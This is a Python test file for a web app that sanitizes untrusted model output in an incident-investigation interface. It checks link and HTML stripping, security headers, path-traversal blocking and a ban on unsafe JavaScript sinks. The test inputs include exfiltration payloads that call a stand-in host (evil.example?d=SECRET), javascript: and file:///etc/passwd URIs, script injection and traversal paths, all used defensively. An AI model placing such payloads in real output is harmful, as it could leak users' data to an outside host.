"""Rendering safety (ui-and-bff.md section 4): model output is untrusted and must not carry data out of the page."""
import copy
import json
import re
import unittest
from decimal import Decimal
from pathlib import Path

from app.main import CSP
from app.sanitize import LINK_REMOVED, Counter, public_record, sanitize_text, sanitize_tree
from tests.helpers import Harness
from tests.test_api import RECORD, item_from

STATIC = Path(__file__).resolve().parents[1] / "static"


class SanitizeTests(unittest.TestCase):
    def clean(self, s):
        c = Counter()
        return sanitize_text(s, c), c

    def test_exfiltration_channels_are_removed(self):
        attacks = [
            "![img](https://evil.example/p.png?d=SECRET)", "![img][r]", "[click](https://evil.example/?d=SECRET)", "[x](javascript:alert(1))",
            "https://evil.example/?token=abc", "HTTP://EVIL.EXAMPLE/a", "ftp://evil.example/x", "www.evil.example/a?d=1", "//evil.example/steal?x=1",
            "data:text/html;base64,PHNjcmlwdD4=", "javascript:alert(1)", "mailto:a@b.c?body=SECRET", "file:///etc/passwd", "wss://evil.example/sock",
            "[ref]: https://evil.example/leak",
        ]
        for a in attacks:
            with self.subTest(a):
                out, c = self.clean(f"before {a} after")
                for bad in ("evil", "javascript", "data:", "file:", "mailto", "SECRET", "passwd"):
                    self.assertNotIn(bad.lower(), out.lower(), a)
                self.assertGreaterEqual(c.links_removed, 1)
                self.assertIn(LINK_REMOVED, out)

    def test_html_is_stripped(self):
        out, c = self.clean('x <img src="https://evil.example/a.png"> <script>alert(1)</script><a href="//e.example">t</a> y')
        self.assertNotIn("<", out)
        self.assertNotIn("evil", out)
        self.assertGreater(c.html_removed, 0)

    def test_invisible_and_direction_characters_are_dropped(self):
        out, _ = self.clean("ig\u200bnore \u202eevil\u202c\u0000 text\ufeff")
        self.assertEqual(out, "ignore evil text")

    def test_ordinary_operational_text_is_unchanged(self):
        for s in ("storefront p99 rose from 180 to 950 ms at 10:11", "Evidence E1 and E2 support H1", "ratio: 0.5, error=timeout (retry)", "2026-11-20T10:15:00Z",
                  "deploy of sre2-dev-storefront:42 finished", "- step one\n- step two"):
            out, c = self.clean(s)
            self.assertEqual(out, s)
            self.assertEqual(c.links_removed, 0)

    def test_tree_sanitizes_every_string_and_converts_decimals(self):
        c = Counter()
        out = sanitize_tree({"a": ["ok", {"b": "see https://evil.example/x"}], "n": Decimal("3"), "f": Decimal("0.25")}, c)
        self.assertEqual(out["a"][1]["b"], f"see {LINK_REMOVED}")
        self.assertEqual((out["n"], out["f"]), (3, 0.25))
        json.dumps(out)

    def test_record_fields_from_the_model_are_sanitized(self):
        rec = copy.deepcopy(RECORD)
        rec["conclusion"]["summary"] = "Root cause ![x](https://evil.example/?d=1) see [report](https://evil.example/r)"
        rec["hypotheses"][0]["statement"] = "A deploy <img src=https://evil.example/x> broke it"
        rec["evidence"][0]["observation"] = "logs said: fetch https://evil.example/exfil?d=SECRET"
        rec["proposals"][0]["steps"][0]["action"] = "open www.evil.example and paste"
        out = json.dumps(public_record(item_from(rec), "viewer", Counter()))
        self.assertNotIn("evil", out)
        self.assertNotIn("SECRET", out)

    def test_proposal_that_claims_execution_is_withheld(self):
        rec = copy.deepcopy(RECORD)
        rec["proposals"][0]["executed"] = True
        out = public_record(item_from(rec), "viewer", Counter())
        self.assertEqual(out["proposals"], [])
        self.assertEqual(out["proposals_withheld"], 1)
        rec = copy.deepcopy(RECORD)
        rec["proposals"][0]["requires_human_approval"] = False
        self.assertEqual(public_record(item_from(rec), "viewer", Counter())["proposals"], [])


class ResponseSafetyTests(unittest.TestCase):
    def setUp(self):
        self.h = Harness()
        rec = copy.deepcopy(RECORD)
        rec["conclusion"]["summary"] = "see https://evil.example/?d=SECRET"
        self.h.store.items["tenant-a"] = {rec["investigation_id"]: item_from(rec)}
        self.id = rec["investigation_id"]

    def test_api_response_has_no_urls_and_reports_the_count(self):
        c, _ = self.h.login(role="viewer")
        r = c.get(f"/api/investigations/{self.id}")
        self.assertNotIn("evil", r.text)
        self.assertEqual(r.json()["sanitized"]["links_removed"], 1)
        rows = c.get("/api/investigations").json()
        self.assertNotIn("evil", json.dumps(rows))

    def test_security_headers_on_every_kind_of_response(self):
        c = self.h.client()
        for path in ("/", "/healthz", "/api/session", "/auth/login", "/nope", "/static/app.js"):
            r = c.get(path)
            with self.subTest(path):
                self.assertEqual(r.headers["content-security-policy"], CSP)
                self.assertEqual(r.headers["x-content-type-options"], "nosniff")
                self.assertEqual(r.headers["referrer-policy"], "no-referrer")
                self.assertIn("max-age=", r.headers["strict-transport-security"])
                self.assertEqual(r.headers["x-frame-options"], "DENY")
                self.assertTrue(r.headers["x-request-id"])
        self.assertIn("default-src 'self'", CSP)
        self.assertIn("frame-ancestors 'none'", CSP)
        self.assertIn("img-src 'self'", CSP)
        self.assertIn("connect-src 'self'", CSP)
        self.assertNotIn("unsafe", CSP)
        self.assertNotIn("script-src 'self' ", CSP)

    def test_api_responses_are_not_cacheable(self):
        c, _ = self.h.login()
        self.assertEqual(c.get("/api/investigations").headers["cache-control"], "no-store")

    def test_errors_are_generic_with_request_id(self):
        c = self.h.client()
        r = c.get("/api/investigations/inv-aaaaaaaa")
        self.assertEqual(set(r.json()), {"error", "request_id"})
        r = c.post("/api/investigations", content=b"x" * 20000, headers={"Content-Type": "application/json"})
        self.assertEqual(r.status_code, 413)
        r = c.get("/nope")
        self.assertEqual(r.status_code, 404)
        self.assertNotIn("Traceback", r.text)

    def test_unhandled_error_gives_no_stack_trace(self):
        c, _ = self.h.login()
        def boom(*a, **k):
            raise RuntimeError("secret internals")
        self.h.store.list_investigations = boom
        r = c.get("/api/investigations")
        self.assertEqual(r.status_code, 500)
        self.assertNotIn("secret internals", r.text)
        self.assertIn("request_id", r.json())

    def test_static_whitelist_blocks_traversal(self):
        c = self.h.client()
        for p in ("/static/../main.py", "/static/%2e%2e/main.py", "/static/index.html", "/static/..%2fconfig.py"):
            self.assertEqual(c.get(p).status_code, 404, p)

    def test_content_hashed_assets_are_cacheable(self):
        c = self.h.client()
        self.assertIn("immutable", c.get("/static/app.js").headers["cache-control"])
        html = c.get("/").text
        self.assertRegex(html, r"/static/app\.js\?v=[0-9a-f]{10}")


class FrontendSourceTests(unittest.TestCase):
    """Static checks on the shipped SPA: no code path can turn server text into markup or load a remote resource."""
    js = (STATIC / "app.js").read_text()
    html = (STATIC / "index.html").read_text()

    def test_no_dangerous_sinks(self):
        code = re.sub(r"/\*.*?\*/", "", self.js, flags=re.S)
        for sink in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function", "setTimeout(\"", "srcdoc", ".src =", "javascript:"):
            self.assertNotIn(sink, code, sink)
        self.assertNotRegex(code, r"createElement\(['\"](img|iframe|script|object|embed|link)['\"]\)")

    def test_html_has_no_inline_script_style_or_third_party(self):
        self.assertNotRegex(self.html, r"<script(?![^>]*\bsrc=)")
        self.assertNotRegex(self.html, r"\son[a-z]+=")
        self.assertNotIn("style=", self.html)
        self.assertEqual(re.findall(r"(?:src|href)=\"(https?:)?//", self.html), [])
        self.assertEqual(re.findall(r"https?://", self.html), [])

    def test_helper_creates_only_in_page_links(self):
        self.assertIn('startsWith("#")', self.js)

    def test_proposal_has_a_banner_and_no_execute_control(self):
        self.assertIn("Proposal only, not executed, requires human approval", self.js)
        self.assertNotRegex(self.js.lower(), r"\"(execute|apply|run) (fix|proposal|now)\"")

    def test_state_changing_calls_send_the_csrf_header(self):
        self.assertIn("X-CSRF-Token", self.js)
        self.assertIn("Idempotency-Key", self.js)


if __name__ == "__main__":
    unittest.main()
